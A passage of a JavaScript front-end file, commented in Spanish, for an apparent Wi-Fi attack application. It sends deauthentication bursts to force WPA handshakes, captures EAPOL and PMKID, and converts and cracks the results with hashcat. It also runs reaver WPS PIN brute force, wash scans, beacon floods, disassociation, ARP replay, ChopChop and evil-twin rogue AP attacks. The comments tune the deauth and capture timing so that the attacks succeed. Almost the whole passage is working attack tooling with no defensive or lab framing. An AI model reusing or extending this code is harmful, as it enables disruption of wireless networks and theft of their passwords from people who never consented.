    throw new Error('el RT3070 es la única radio monitor: el monitor y el TX WinUSB no pueden ser el mismo chip; añade una segunda radio (RT73)');
  }
  let monCh = null;
  try { const st = await window.__invoke('monitor_status', { ifaceGuid: ad.guid }); monCh = st && parseInt(st.channel) || null; } catch {}
  // Activar monitor y FIJAR el canal de verdad (medido: sin esto se transmite
  // en CH4 y se escucha en CH1 → 0 EAPOL; sin monitor el watcher ve 0 paquetes).
  try {
    const am = await window.__invoke('activate_monitor', { ifaceGuid: ad.guid, channel: ch });
    if (!(am && am.success)) log('[deauth] aviso activate_monitor: ' + ((am && am.message) || '?'), 'warn');
  } catch (e) { log('[deauth] aviso activate_monitor: ' + e, 'warn'); }
  try {
    const sc = await window.__invoke('set_monitor_channel', { ifaceGuid: ad.guid, channel: ch });
    if (!(sc && sc.success)) log('[deauth] aviso: no se pudo fijar el canal del monitor: ' + ((sc && sc.message) || '?'), 'warn');
  } catch (e) { log('[deauth] aviso set_monitor_channel: ' + e, 'warn'); }
  // Verificación real del canal por beacons (el readback OID es cacheado).
  // Si el canal RF NO coincide, abortar de verdad el TX: antes el throw caía
  // en este catch, que solo logueaba, y la ráfaga seguía en canal equivocado.
  let vrOk = true;
  try {
    const vr = window.channelVerify(await window.__invoke('verify_channel_rf', { guid: ad.guid, secs: 3, bssid }));
    log('[deauth] verificación RF: ' + vr.message, 'info');
    if (!vr.success) {
      vrOk = false;
      throw new Error('no se pudo verificar RX: ' + vr.message);
    }
    // 0 tramas NO es un canal equivocado: es una radio que no entrega 802.11
    // en monitor. Antes se seguía transmitiendo y se culpaba al canal.
    if (!vr.rx_alive) {
      vrOk = false;
      throw new Error('monitor RX 0 tramas: la radio no entrega 802.11 en monitor. ' +
        'Conecta un RT73 o pulsa Atacar para la vía AIC (Handshake 1 paso). Abortando TX.');
    }
    const dom = vr.dominant;
    const hits = vr.target_hits;
    // FIX 2026-11-27: los BEACONS DEL OBJETIVO son la prueba fiable del canal.
    // El "canal dominante" se calcula de TODOS los beacons capturados y puede
    // estar dominado por un AP vecino (o por IEs mal parseados) → antes daba
    // CH48/CH184 y el cazador abortaba CADA ciclo sin transmitir nunca.
    // Regla: si vemos beacons del objetivo (hits > 0), el canal está bien,
    // aunque el canal dominante sea otro.
    if (hits === 0) {
      vrOk = false;
      throw new Error('el AP objetivo no emite beacons → no está en este canal. Abortando TX.');
    }
    if (hits > 0) {
      log('[deauth] ' + hits + ' beacon(es) del objetivo vistos en CH' + ch + ' → canal confirmado (dominante CH' + dom + ' ignorado, es ruido).', 'ok');
    }
  } catch (e) {
    if (!vrOk) throw e;   // aborte real del TX (no silenciar)
    log('[deauth] verify_channel_rf: ' + e, 'warn');
  }
  const daMac = da && String(da).length === 17 ? String(da).toUpperCase() : null;
  // El AIC solo transmite por WinUSB. Antes se asumía "antena actual = AIC" y
  // TODO deauth dirigido iba a `aic_deauth`: en un setup RT3070+RT73 (sin AIC)
  // eso rompía el flujo. Ahora se decide con el hardware REAL detectado.
  const useAicDeauth = !!daMac && window.uifipillIsAic(roles.any);
  // Fix 2026-11-30 (cazador): el monitor ya va a la radio libre (RT73). Si el
  // RT3070 sigue en netr28ux NO hay TX: se prepara UNA vez (netr28ux→WinUSB,
  // UAC; sin kick FIRMWARE(8)) y se re-verifica de verdad con usb_raw_status.
  let ust = await window.__invoke('usb_raw_status').catch(e => ({ success: false, message: String(e) }));
  if (!useAicDeauth && !(ust && ust.success) && roles.dual && true) {
    if (await window.prepareTx()) {
      ust = await window.__invoke('usb_raw_status').catch(e => ({ success: false, message: String(e) }));
    }
  }
  if (!useAicDeauth && !(ust && ust.success)) {
    const te = new Error('RT3070 no accesible por WinUSB (' + ((ust && ust.message) || '?') + '). ' +
      (roles.dual
        ? 'Pulsa «Preparar TX (WinUSB)» (sale UAC) y reintenta: el monitor ya usa RT73.'
        : 'Necesitas una segunda radio (RT73) para capturar mientras el RT3070 transmite.'));
    te.code = 'TX_NOT_WINUSB';
    throw te;
  }
  // Read-back del TX: solo se exige que el RT3070 quede en el canal pedido.
  // El canal del monitor NO se compara por OID: su readback es cacheado y no
  // fiable (medido: pedir CH11 y leer Some(1)); el canal REAL del monitor ya se
  // verificó por beacons del objetivo en `verify_channel_rf`.
  const pf = useAicDeauth ? { ok: true, message: 'AIC8800D80 (TX dirigido via aic_deauth)' } : await window.__invoke('usb_raw_tx_preflight', { channel: ch, monitor_channel: null });
  if (!useAicDeauth && !(pf && pf.ok)) throw new Error((pf && pf.message) || 'preflight TX falló');
  log('[deauth] ' + (pf.message || 'preflight OK') + (monCh && monCh !== ch ? ' (OID monitor cacheado CH' + monCh + ' ignorado; canal real verificado por beacons)' : ''), 'ok');

  // El RT3070 (TX, WinUSB) y la radio monitor de captura (Npcap) son DOS
  // radios distintas: pueden trabajar a la vez. Medido 2026-11-26: empezar la
  // captura DESPUÉS de la ráfaga hacía perder M1/M2 (el cliente se reconecta
  // durante los pasadas) y los .pcap salían con un M3 suelto → 0 hashes.
  // Estrategia:
  // 1) Arrancar el watcher ANTES de transmitir (captura continua).
  // 2) Ráfaga de deauth; se corta sola en cuanto llega `eapol-detected`.
  // 3) El watcher sigue grabando EAPOL_TAIL tras el primer frame (M1+M2+M3).
  const framesPerPass = 2;
  const maxPasses = args.sustained ? 5 : (da ? 3 : 4);
  const watchSecs = Math.max(15, Math.min(60, parseInt(args.watch_secs) || 30));
  window._eapolSeen = false;
  const watcher = window.__invoke('capture_until_eapol', { ifaceGuid: ad.guid, bssid, durationSecs: watchSecs, raw: true })
    .catch(e => ({ success: false, message: String(e), packets: 0, eapol: false, output_file: '' }));
  let passes = 0, initFails = 0;
  while (passes < maxPasses && !useAicDeauth) {
    if (window._eapolSeen) { log('[deauth] EAPOL visto: paro TX para no romper M3/M4.', 'ok'); break; }
    if (window._simpleStop || (args._hunter && window._hunterStopRequested)) break;
    try {
      const ini = await window.__invoke('usb_raw_init', { channel: ch });
      if (!(ini && ini.success)) {
        initFails++;
        if (initFails >= 3) { log('[deauth] 3 fallos de init: paro TX.', 'error'); break; }
        await new Promise(res => setTimeout(res, 1500));
        continue;
      }
      initFails = 0;
      const r = await window.__invoke('usb_raw_deauth', {
        bssid, channel: ch, count: framesPerPass, target_mac: da, reason: 7, delay_ms: 100,
      });
      if (!args._hunter || (passes + 1) % 3 === 0 || !(r && r.success)) {
        log('[deauth] pasada ' + (passes + 1) + '/' + maxPasses + ': ' + (r && r.message || 'sin respuesta'), (r && r.success) ? 'ok' : 'error');
      }
    } catch (e) { log('[deauth] error en pasada ' + (passes + 1) + ': ' + e, 'error'); }
    passes++;
    await new Promise(res => setTimeout(res, 1500));
  }
  if (useAicDeauth) {
    const freq = window.channelToFreqMhz(ch);
    if (!freq) throw new Error('canal ' + ch + ' sin frecuencia válida para el TX AIC');
    const de = await window.__invoke('aic_deauth', { bssid, freq, client: daMac, floodSecs: 2, reason: 7, tailSecs: 3 });
    const deOk = !!(de && de.success);
    log('[deauth] ' + (de && de.message || 'sin respuesta'), deOk ? 'ok' : 'error');
    passes = 1;
  }
  log('[deauth] ráfaga completada (' + passes + ' pasadas). Esperando al watcher EAPOL...', 'info');
  const cap = await watcher;
  if (!(cap && cap.success)) throw new Error((cap && cap.message) || 'captura fallo');
  if (!cap.eapol) return { success: false, output_file: cap.output_file, pcapng: cap.output_file, message: cap.message, passes };
  // Conversión + validación REAL: sin línea WPA*01/WPA*02 no hay material.
  // El ESSID es obligatorio para hashcat (PMK se deriva de pass+ESSID):
  // lo pasamos si lo sabemos; si no, el conversor lo lee de los beacons.
  const conv = await window.__invoke('pcap_to_22000', { pcapPath: cap.output_file, ssid: args.ssid || null });
  let total = 0;
  if (conv && conv.success && conv.output_file) {
    try { const ins = await window.__invoke('inspect_hash', { hashPath: conv.output_file }); total = parseInt(ins && ins.total) || 0; } catch {}
  }
  const ok = !!(conv && conv.success && total > 0);
  return {
    success: ok,
    output_file: conv && conv.output_file || '',
    pcapng: cap.output_file,
    hashes: total,
    passes,
    message: ok ? '⚡ .22000 válido con ' + total + ' hash(es) + pcapng crudo guardado.' : 'EAPOL visto pero sin hash crackeable en la conversión (reintentar).',
  };
  } finally { window._deauthRunning = false; }
};

// ── RETIRADO 2026-12-03: auto-gatillo M1/M2 (wifi_probe_trigger) ────────────
// Fabricaba un cliente con clave inventada → su M2 no es crackeable. El
// comando `wifi_probe_trigger` ya no está registrado en el backend. La vía
// medida para un AP sin clientes es deauth a un cliente REAL o, con AIC8800D80,
// `window.runAicHandshake` (aic_handshake: deauth + EAPOL + .22000 en 1 paso; crack = plan dirigido).

// Reclama el id ANTES de lanzar el ataque. Si ya hay otro en curso NO se pisa
// currentAttackId: si se pisara, el attack-completed del ataque real no haría
// match (id distinto) y el lock de UI quedaría pegado hasta recargar (bug F5).
function claimAttack(id) {
  if (attackIsBusy()) {
    log('⚠️ Ya hay un ataque en curso; deténlo antes de lanzar otro.', 'warn');
    return false;
  }
  currentAttackId = id;
  return true;
}

// ── Attack invocations ──────────────────────────────────────────────────────
window.capturePmkid = async function () {
  const bssid = getSelectedBssid(); if (!bssid) return;
  const chRaw = valOrEmpty($('pmkid-chan').value);
  const ch    = chRaw ? parseInt(chRaw) : selectedChannel();
  const iface = valOrEmpty($('pmkid-iface').value) || undefined;
  const dur   = $('pmkid-dur').value ? parseInt($('pmkid-dur').value) : 120;
  if (!claimAttack(`pmkid_${bssid.replace(/:/g,'')}`)) return false;
  showProgress(true);
  updateProgress(10, 'Iniciando PMKID capture...');
  return invokeAttack('pmkid_capture_bg', { bssid, channel: ch, durationSeconds: dur, iface });
};

window.captureNative = async function () {
  const iface = valOrEmpty($('pmkid-iface').value) || undefined;
  const dur = $('pmkid-dur').value ? parseInt($('pmkid-dur').value) : 30;
  if (!iface) { log('Indica el GUID NPF_{…} en Interfaz (modal «Activar modo monitor»).', 'warn'); return; }
  log(`>>> Rust invoke → native_capture (bloquea ~${dur}s, modo monitor requerido)…`, 'info');
  try {
    const r = await window.__invoke('native_capture', { ifaceGuid: iface, durationSecs: dur });
    log(r.message || JSON.stringify(r), r.success ? 'ok' : 'error');
    if (r.success && r.output_file) {
      log(`Convierte con: pcap_to_22000 ← ${r.output_file}`, 'info');
      const conv = $('convert-native-pcap');
      if (conv) conv.value = r.output_file;
    }
  } catch (err) {
    log(`[FATAL native_capture] ${err}`, 'error');
  }
};

window.convertPmkid = async function () {
  const pcap = valOrEmpty($('convert-pcap').value);
  if (!pcap) { log('Especifica el archivo .pcapng a convertir.', 'warn'); return; }
  return invokeAttack('pmkid_convert', { pcapngPath: pcap, outputDir: undefined });
};

window.convertPmkidNative = async function () {
  const pcap = valOrEmpty($('convert-native-pcap').value);
  const out  = valOrEmpty($('convert-native-outdir').value) || undefined;
  if (!pcap) { log('Especifica el archivo .pcapng a convertir (nativo).', 'warn'); return; }
  return invokeAttack('pcap_to_22000', { pcapPath: pcap, outputDir: out || undefined });
};

window.crackPmkid = async function () {
  const hash = valOrEmpty($('crack-hash').value);
  const wl   = valOrEmpty($('crack-wordlist').value);
  if (!hash) { log('Especifica el archivo .22000 a crackear.', 'warn'); return; }
  return invokeAttack('pmkid_crack', {
    hashFile: hash,
    wordlist:  wl || undefined,
    attackMode: undefined,
  });
};

window.wpsBrute = async function () {
  const bssid = getSelectedBssid(); if (!bssid) return false;
  const iface = valOrEmpty($('wps-iface').value) || 'wlan0';
  const chEl = $('wps-chan');
  const chRaw = (chEl && valOrEmpty(chEl.value)) || '';
  const ch = chRaw ? parseInt(chRaw) : selectedChannel();
  // Linux-only: reaver en WSL2 (PIN/Pixie) sobre la antena USB RT73.
  // El botón PBC usa otra ruta (wps_pbc_attack_bg) y AIC nativo sigue aparte.
  const atkId = `wps_${bssid.replace(/:/g, '')}`;
  if (!claimAttack(atkId)) return false;
  showProgress(true);
  updateProgress(10, 'Iniciando WPS bruteforce (Linux/reaver)...');
  setAttackRunning(true, 'Linux: reaver en curso…');
  try {
    const r = await window.__invoke('linux_reaver', {
      bssid, channel: ch, pin: null, pixie: false, seconds: 90,
    });
    if (r && r.output) log(r.output, 'ok');
    if (r && r.message) log('[linux] ' + r.message, r.success ? 'ok' : 'warn');
    renderWpsResult((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    log('[linux] WPS bruteforce FATAL: ' + e, 'error');
    return false;
  } finally {
    currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

// ── Wash: tabla visual + clic → objetivo ─────────────────────────────────
// Pinta SOLO las entradas reales de parse_wash (nada inventado). Clic en fila
// fusiona el AP en lastNets (si netsh no lo vio) y lo selecciona como objetivo
// de TODO el tab Ataque (BSSID/SSID/canal sincronizados — regla del canal).

// E0-43: traduce los atributos WPS del IE a algo accionable, sin inventar.
// `wps_config_methods` es un bitmap (0x0004 Label, 0x0008 Display,
// 0x0080/0x0280/0x0480 botón, 0x0100 Keypad, 0x2000/0x4000 pantalla física);
// `wps_password_id` 0/1/2 = PIN (por defecto/usuario/fábrica), 4 = PBC, 5 = NFC.
function wpsDetail(e) {
  const m = (e && typeof e.wps_config_methods === 'number') ? e.wps_config_methods : null;
  const pid = (e && typeof e.wps_password_id === 'number') ? e.wps_password_id : null;
  const st = (e && typeof e.wps_state === 'number') ? e.wps_state : null;
  const bits = (b) => (m !== null && (m & b) !== 0);
  const hasLabel = bits(0x0004);
  const hasKeypad = bits(0x0100);
  const hasDisplay = bits(0x0008) || bits(0x2000) || bits(0x4000);
  const hasPbc = bits(0x0080) || bits(0x0280) || bits(0x0480) || pid === 4;
  const hasPin = hasLabel || hasKeypad || hasDisplay || pid === 0 || pid === 1 || pid === 2 || pid === 5;
  let pinSource = '';
  if (hasLabel) pinSource = 'etiqueta';
  else if (hasDisplay) pinSource = 'pantalla';
  else if (hasKeypad) pinSource = 'teclado';
  else if (pid === 2) pinSource = 'PIN de fábrica';
  else if (pid === 0 || pid === 1) pinSource = 'PIN por defecto';
  const methods = !m && pid === null ? ''
    : hasPin && hasPbc ? 'PIN+PBC'
    : hasPin ? (pinSource ? 'PIN ' + pinSource : 'PIN')
    : hasPbc ? 'solo PBC (botón)'
    : '';
  const state = st === 1 ? 'sin configurar' : st === 2 ? 'configurado' : '';
  const tip = [
    e && e.wps_version ? 'WPS ' + e.wps_version : 'WPS',
    m !== null ? 'métodos 0x' + m.toString(16).padStart(4, '0') : '',
    pid !== null ? 'DevicePasswordID ' + pid : '',
    state ? 'estado: ' + state : '',
    e && e.wps_locked ? 'AP Setup Locked' : '',
    e && e.wps_selected_registrar ? 'registrador activo' : '',
  ].filter(Boolean).join(' · ');
  return { methods, state, tip, hasPin, hasPbc };
}

function renderWashRows(entries) {
  const tb = $('wash-tbody');
  const cnt = $('wash-count');
  if (!tb) return;
  const selectedBssid = valOrEmpty(document.querySelector('#wash-tbody tr.selected')?.dataset?.bssid || ''); // F14 cont.88
  if (cnt) cnt.style.display = 'none';
  if (!entries) {
    tb.innerHTML = '<tr class="empty-row"><td colspan="5"><div class="empty-state">' +
      '<span class="ei">&#129534;</span><p>Encuestando… wash tarda hasta 60 s</p>' +
      '</div></td></tr>';
    return;
  }
  if (!entries.length) {
    tb.innerHTML = '<tr class="empty-row"><td colspan="5"><div class="empty-state">' +
      '<span class="ei">&#128533;</span><p>Sin APs con WPS en el canal escaneado (¿canal equivocado?)</p>' +
      '</div></td></tr>';
    if (cnt) { cnt.textContent = '0 APs WPS'; cnt.style.display = 'inline'; }
    return;
  }
  tb.innerHTML = entries.map(e => {
    const locked = !!e.wps_locked;
    const det = wpsDetail(e);
    return '<tr data-bssid="' + escAttr(e.bssid || '') + '"' +
      ' data-ssid="' + escAttr(e.essid || '') + '"' +
      ' data-channel="' + (parseInt(e.channel) || 0) + '"' +
      ' data-wps="' + escAttr(e.wps_version || '') + '"' +
      ' data-locked="' + (locked ? '1' : '0') + '"' +
      ' style="cursor:pointer" title="' + escAttr('Clic: usar como objetivo · ' + det.tip) + '">' +
      '<td class="td-bssid">' + esc(e.bssid || '') + '</td>' +
      '<td class="td-num">' + (parseInt(e.channel) || '?') + '</td>' +
      '<td>' + (e.wps_version ? 'WPS ' + esc(e.wps_version) : '—') +
        (det.methods ? ' <span style="color:var(--muted);font-size:.85em">' + esc(det.methods) + '</span>' : '') +
        (det.state ? ' <span style="color:var(--muted);font-size:.85em">(' + esc(det.state) + ')</span>' : '') +
      '</td>' +
      '<td>' + (locked
        ? '<b style="color:var(--red)">LOCKED</b>'
        : '<span style="color:var(--green)">abierta</span>') + '</td>' +
      '<td class="td-ssid">' + esc(e.essid || '(sin ESSID)') + '</td>' +
      '</tr>';
  }).join('');
  if (selectedBssid) {
    const wanted = String(selectedBssid).toUpperCase();
    tb.querySelectorAll('tr').forEach(tr => {
      if (String(tr.dataset.bssid || '').toUpperCase() === wanted) tr.classList.add('selected');
    });
  }
  if (cnt) {
    cnt.textContent = `${entries.length} AP${entries.length === 1 ? '' : 's'} WPS`;
    cnt.style.display = 'inline';
  }
}

function selectWashTarget(d) {
  const bssid = d.bssid;
  if (!bssid) return;
  const ssid = d.ssid || 'Red WPS sin ESSID';
  const channel = parseInt(d.channel) || 0;
  const wps = d.wps || '';
  const locked = d.locked === '1';
  // Si el AP no salió en el scan netsh, el dropdown no tendría opción: se añade.
  if (!lastNets.some(n => (n.bssid || '').toUpperCase() === bssid.toUpperCase())) {
    lastNets.push({ ssid, bssid, channel, signal: 0, security: 'WPS' + (wps ? ' ' + wps : '') });
    syncTargetList();
  }
  const sel = $('attack-bssid');
  if (sel) sel.value = bssid;
  document.querySelectorAll('#wash-tbody tr.selected').forEach(r => r.classList.remove('selected'));
  try {
    const row = document.querySelector(`#wash-tbody tr[data-bssid="${CSS.escape(bssid)}"]`);
    if (row) row.classList.add('selected');
  } catch (e) { /* CSS.escape no disponible: sin highlight */ }
  log(`Objetivo WPS: ${ssid} (${bssid}) CH${channel || '?'}${locked ? ' · LOCKED' : ' · WPS abierta'}`, 'ok');
  selectNetwork(bssid, ssid, 0, channel, 'WPS' + (wps ? ' ' + wps : '') + (locked ? ' LOCKED' : ''));
}

document.getElementById('wash-tbody')?.addEventListener('click', (e) => {
  try {
    const tr = e.target.closest('tr');
    if (!tr || !tr.dataset.bssid) return;
    selectWashTarget(tr.dataset);
  } catch (err) { log(`Error al seleccionar fila wash: ${err}`, 'error'); }
});

function mergeWpsEntries(entries) {
  const list = Array.isArray(entries) ? entries : [];
  window._wpsInfo = window._wpsInfo || Object.create(null);
  for (const e of list) {
    const key = String(e.bssid || '').toUpperCase();
    if (!key) continue;
    window._wpsInfo[key] = {
      wps_known: true,
      wps_version: e.wps_version || '',
      wps_locked: !!e.wps_locked,
      wps_config_methods: (typeof e.wps_config_methods === 'number') ? e.wps_config_methods : null,
      wps_password_id: (typeof e.wps_password_id === 'number') ? e.wps_password_id : null,
      wps_state: (typeof e.wps_state === 'number') ? e.wps_state : null,
      wps_selected_registrar: !!e.wps_selected_registrar,
      ssid: e.essid || e.ssid || '',
      channel: e.channel || 0,
      measuredAt: Date.now(),
    };
    const match = lastNets.find(x => String(x.bssid || '').toUpperCase() === key);
    if (match) {
      match.wps_known = true;
      match.wps_version = e.wps_version || '';
      match.wps_locked = !!e.wps_locked;
      match.wps_config_methods = (typeof e.wps_config_methods === 'number') ? e.wps_config_methods : null;
      match.wps_password_id = (typeof e.wps_password_id === 'number') ? e.wps_password_id : null;
      match.wps_state = (typeof e.wps_state === 'number') ? e.wps_state : null;
      if (!match.ssid && (e.essid || e.ssid)) match.ssid = e.essid || e.ssid;
      if (!match.channel && e.channel) match.channel = e.channel;
    }
  }
  renderWashRows(list);
  try { renderRowsKeepSelection(lastNets); } catch (e) {} // F14 cont.88
}

window.doWashScan = async function () {
  if (!claimAttack('wash_scan')) return false;
  const chEl = $('wash-chan');
  const chRaw = (chEl && valOrEmpty(chEl.value)) || '';
  const ch = chRaw ? parseInt(chRaw) : undefined;
  showProgress(true);
  updateProgress(10, 'Wash scan WPS (Linux)…');
  renderWashRows(null);
  // Feedback visual durante el survey (30-60 s): el % avanza y marca los segundos.
  const t0 = Date.now();
  const tick = setInterval(() => {
    if (currentAttackId !== 'wash_scan') return;
    const s = Math.round((Date.now() - t0) / 1000);
    updateProgress(Math.min(60, 10 + s * 2), `Encuestando… ${s} s`);
  }, 1000);
  try {
    // Linux-only: wash en WSL2 sobre la antena USB RT73 (2,4 GHz).
    // No hay fallback Npcap/Windows.
    const r = await window.__invoke('linux_wps_scan', { seconds: ch ? 20 : 30 });
    const all = (r && r.wps) || [];
    const entries = ch ? all.filter(e => parseInt(e.channel) === ch) : all;
    const n = entries.length;
    // WPS columna principal: sólo mergea APs WPS reales; NO marca ausentes como no-WPS.
    mergeWpsEntries(entries);
    log('Wash (Linux): ' + n + ' red' + (n === 1 ? '' : 'es') + ' WPS.' + (n ? ' Clic en una fila para usarla como objetivo.' : ''), n ? 'ok' : 'warn');
    entries.forEach(function(e) {
      const d = wpsDetail(e);
      const wps = e.wps_version
        ? ('WPS ' + e.wps_version + (d.methods ? ' · ' + d.methods : '') + (d.state ? ' · ' + d.state : '') + (e.wps_locked ? ' LOCKED' : ''))
        : 'sin WPS';
      log(' ' + e.bssid + ' CH' + (e.channel || '?') + ' ' + wps + ' ' + (e.essid || ''), e.wps_locked ? 'warn' : 'info');
    });
    updateProgress(100, n ? `${n} APs WPS encontrados` : 'Sin resultados WPS');
    const unlocked = entries.filter(e => e.wps_version && !e.wps_locked).length;
    flowResult(n ? `WPS: ${n} red(es)${unlocked ? ` · ${unlocked} ABIERTA(S) — el PIN es la vía` : ' · todas con bloqueo'}. Clic en una fila para usarla como objetivo.`
      : 'WPS: sin redes. Revisa la antena USB/WSL y los canales.');
    renderHero();
    // Linux wash es síncrono: no hay stream de attack-progress. Si no hay
    // resultados, la salida cruda y una pista accionable sí son útiles.
    if (!n) { log(r && r.output, 'output'); log('Linux wash sin APs WPS: comprueba que la antena USB esté adjunta en WSL2 y que la radio esté en monitor.', 'warn'); }
  } catch (e) {
    log('Wash ERROR: ' + e, 'error');
    renderWashRows([]);
  } finally {
    clearInterval(tick);
    // Limpieza defensiva si falló el invoke (sin evento attack-completed).
    if (currentAttackId === 'wash_scan') {
      currentAttackId = null;
      showProgress(false);
      setAttackRunning(false);
    }
  }
};

// Resultado WPS: parsea SOLO líneas reales del stdout de reaver/bully.
// reaver → `[+] WPS PIN: '12345670'` / `[+] WPA PSK: 'x'`;
// bully  → `[+] Pin is 12345670` / `[+] Key is 'x'`. Si no hay match, el
// panel queda oculto (nunca se muestra un PIN/PSK inventado).
function renderWpsResult(text) {
  const box = $('wps-result');
  if (!box) return;
  const pinM = String(text || '').match(/WPS\s*PIN:\s*['"]?([0-9]{8})/i)
    || String(text || '').match(/\bPin\s+is\s*['"]?([0-9]{8})/i);
  const pskM = String(text || '').match(/(?:WPA|WPS)\s*PSK:\s*['"]?([^'"\s]+)/i)
    || String(text || '').match(/\bKey\s+is\s*['"]?([^'"\s]+)/i);
  const pin = pinM ? pinM[1] : null;
  const psk = pskM ? pskM[1] : null;
  if (!pin && !psk) { box.style.display = 'none'; return; }
  const pe = $('wps-result-pin'), se = $('wps-result-psk');
  if (pe) pe.textContent = pin ? 'WPS PIN: ' + pin : '';
  if (se) se.textContent = psk ? 'WPS PSK: ' + psk : '';
  box.style.display = 'block';
  if (pin) log(`🔑 WPS PIN (stdout real): ${pin}`, 'ok');
  if (psk) log(`🔑 WPS PSK (stdout real): ${psk}`, 'ok');
  flowResult(`WPS: PIN ${pin || '—'} · PSK ${psk || '—'}`);
}

window.captureHandshake = async function () {
  const bssid = getSelectedBssid(); if (!bssid) return;
  const essid = valOrEmpty($('handshake-essid').value) || undefined;
  const chRaw = valOrEmpty($('handshake-chan').value);
  const ch    = chRaw ? parseInt(chRaw) : selectedChannel();
  const iface = valOrEmpty($('handshake-iface').value) || undefined;
  const dur   = $('handshake-dur').value ? parseInt($('handshake-dur').value) : 60;
  if (!claimAttack(`handshake_${bssid.replace(/:/g,'')}`)) return false;
  showProgress(true);
  updateProgress(10, 'Iniciando handshake capture...');
  return invokeAttack('capture_handshake_bg', { bssid, essid, channel: ch, durationSeconds: dur, iface });
};

window.crackHandshake = async function () {
  const hash  = valOrEmpty($('crack-handshake-hash').value);
  const wl    = valOrEmpty($('crack-handshake-wordlist').value);
  const atk   = valOrEmpty($('crack-handshake-mode').value) || '0';
  const sess  = valOrEmpty($('crack-handshake-session').value) || undefined;
  if (!hash) { log('Especifica el archivo .hccapx o .22000 a crackear.', 'warn'); return; }
  return invokeAttack('crack_handshake', {
    hashFile: hash,
    wordlist:  wl || undefined,
    attackMode: parseInt(atk) || undefined,
    sessionName: sess || undefined,
  });
};

window.doDeauth = async function () {
  const bssid  = valOrEmpty($('deauth-bssid').value);
  const client = valOrEmpty($('deauth-client').value) || undefined;
  const cnt    = valOrEmpty($('deauth-count').value) || '10';
  const iface  = valOrEmpty($('deauth-iface').value) || 'wlan0mon';

  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`Deauth: AP=${bssid} client=${client || 'broadcast'} cnt=${cnt} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('deauth_inject', { bssid, clientMac: client, count: parseInt(cnt) || 10, iface });
};

window.doDisassoc = async function () {
  const bssid  = valOrEmpty($('deauth-bssid').value);
  const client = valOrEmpty($('deauth-client').value) || undefined;
  const cnt    = valOrEmpty($('deauth-count').value) || '5';
  const iface  = valOrEmpty($('deauth-iface').value) || 'wlan0mon';

  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`Disassoc: AP=${bssid} client=${client || 'broadcast'} cnt=${cnt} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('disassoc_inject', { bssid, clientMac: client, count: parseInt(cnt) || 5, iface });
};

window.doBeaconFlood = async function () {
  const essid = valOrEmpty($('beacon-essid').value);
  const ch    = valOrEmpty($('beacon-chan').value) || '1';
  const cnt   = valOrEmpty($('beacon-count').value) || '50';
  const iface = valOrEmpty($('beacon-iface').value) || undefined;
  if (!essid) { log('Especifica un ESSID para el beacon flood.', 'warn'); return; }
  log(`Beacon flood: ESSID=${essid} chan=${ch} beacons=${cnt} iface=${iface || 'auto'}`, 'warn');
  showProgress(true);
  return invokeAttack('beacon_flood', { essid, bssid: undefined, channel: parseInt(ch) || 1, beaconCount: parseInt(cnt) || 50, iface });
};

window.doAirodumpScan = async function () {
  const chRaw   = valOrEmpty($('airodump-chan').value);
  const ch      = chRaw ? parseInt(chRaw) : 0;
  const dur     = valOrEmpty($('airodump-dur').value) ? parseInt($('airodump-dur').value) : 60;
  const bssid   = valOrEmpty($('airodump-bssid').value) || undefined;
  const iface   = valOrEmpty($('airodump-iface').value) || undefined;
  log(`airodump: ch=${ch || 'todos'} dur=${dur}s bssid=${bssid || 'ninguno'} iface=${iface || 'auto'}`, 'info');
  if (!claimAttack('airodump_scan')) return false;
  showProgress(true);
  updateProgress(10, 'Iniciando escaneo airodump...');
  return invokeAttack('scan_airodump_bg', { bssidFilter: bssid, channelFilter: ch || undefined, durationSecs: dur, iface });
};

window.doArpreply = async function () {
  const bssid = valOrEmpty($('arpreply-bssid').value);
  const mac   = valOrEmpty($('arpreply-mac').value) || undefined;
  const iface = valOrEmpty($('arpreply-iface').value) || 'wlan0mon';
  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`ARP Replay: AP=${bssid} mac=${mac || 'interfaz'} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('arp_replay_inject', { targetBssid: bssid, address: mac, iface });
};

window.doWpsPbc = async function () {
  const bssid = valOrEmpty($('wpspbc-bssid').value);
  const iface = valOrEmpty($('wpspbc-iface').value) || 'wlan0';
  const chEl = $('wpspbc-chan');
  const chRaw = (chEl && valOrEmpty(chEl.value)) || '';
  const channel = chRaw ? parseInt(chRaw) : selectedChannel();
  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`WPS PBC: BSSID=${bssid} iface=${iface}`, 'warn');
  if (!claimAttack(`wpspbc_${bssid.replace(/:/g,'')}`)) return false;
  showProgress(true);
  return invokeAttack('wps_pbc_attack_bg', { bssid, iface, channel });
};

window.doChopChop = async function () {
  const bssid    = valOrEmpty($('chopchop-bssid').value);
  const srcMac   = valOrEmpty($('chopchop-mac').value) || undefined;
  const iface    = valOrEmpty($('chopchop-iface').value) || 'wlan0mon';
  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`ChopChop: AP=${bssid} src=${srcMac || 'interfaz'} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('chopchop_inject', { targetBssid: bssid, sourceMac: srcMac, iface });
};

window.doRogueAp = async function () {
  const essid  = valOrEmpty($('rogue-essid').value);
  const bssid  = valOrEmpty($('rogue-bssid').value) || undefined;
  const ch     = valOrEmpty($('rogue-chan').value) || '1';
  const iface  = valOrEmpty($('rogue-iface').value) || 'wlan0mon';
  if (!essid) { log('Especifica el ESSID del AP falso.', 'warn'); return; }
  log(`Evil Twin: ESSID=${essid} BSSID=${bssid || 'aleatorio'} chan=${ch} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('rogue_ap', { essid, bssid, channel: parseInt(ch) || 1, iface });
};

// Wrapper usado por los botones onclick="doCmd('name', handler)"
window.doCmd = function (cmdName, handler) {
  log(`>>> [${cmdName}] ejecutando…`, 'info');
  try {
    const result = handler();
    if (result instanceof Promise) {
      result.catch(err => log(`[${cmdName}] error: ${err}`, 'error'));
    }
    return result;
  } catch (err) {
    log(`[${cmdName}] error: ${err}`, 'error');
  }
};

// `ownsLock`: los orquestadores (startAutoAttack) ya han puesto el lock de UI
